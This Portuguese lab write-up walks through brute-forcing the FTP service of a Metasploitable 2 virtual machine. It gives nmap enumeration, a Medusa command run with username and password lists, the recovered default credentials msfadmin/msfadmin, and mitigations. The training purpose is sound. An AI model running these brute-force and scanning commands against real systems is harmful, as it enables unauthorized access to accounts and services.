# 03 — Cenário 1: Força bruta em FTP

**Alvo:** serviço FTP (porta 21) do Metasploitable 2 — **vsftpd 2.3.4**, um FTP antigo com falhas conhecidas.

## Passo 1 — Enumeração com Nmap
```bash
nmap -sV -p 21,22,80,445,139 192.168.56.101
```
| Flag | Significado |
|---|---|
| `-sV` | Detecta a **versão** do serviço em cada porta |
| `-p 21,22,80,445,139` | Portas comuns: FTP(21), SSH(22), HTTP(80), SMB(139/445) |

Resultado: `21/ftp vsftpd 2.3.4`, `22/ssh OpenSSH 4.7p1`, `80/http Apache 2.2.8`, `139/445 Samba smbd 3.X` — tudo aberto.

## Passo 2 — Testar o serviço FTP
```bash
ftp 192.168.56.101
```
Um login manual qualquer (ex.: `admin`) retorna `530 Login incorrect` → o serviço responde, mas sem credencial válida não há acesso. É o que o brute force vai resolver.

## Passo 3 — Wordlists
`usuarios.txt` e `senhas.txt` — texto simples, um valor por linha.

## Passo 4 — Medusa contra o FTP
```bash
medusa -h 192.168.56.101 -U usuarios.txt -P senhas.txt -M ftp -t 6
```
| Flag | Significado |
|---|---|
| `-h` | IP do alvo |
| `-U` / `-P` | Arquivo de usuários / de senhas |
| `-M ftp` | Módulo do protocolo FTP |
| `-t 6` | 6 threads simultâneas (mais velocidade) |

**Resultado:**
```
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

## Passo 5 — Validar acesso remoto
```bash
ftp 192.168.56.101
# login com msfadmin / msfadmin → acesso confirmado
```

## Vulnerabilidade e mitigação (resumo)
- **Causa raiz:** senha padrão (`msfadmin/msfadmin`) + serviço sem limite de tentativas + FTP em texto claro.
- **Mitigação:** senha forte, `fail2ban`/lockout, migrar para **SFTP/FTPS**, desativar FTP legado. (Completo em `06-mitigacoes.md`.)
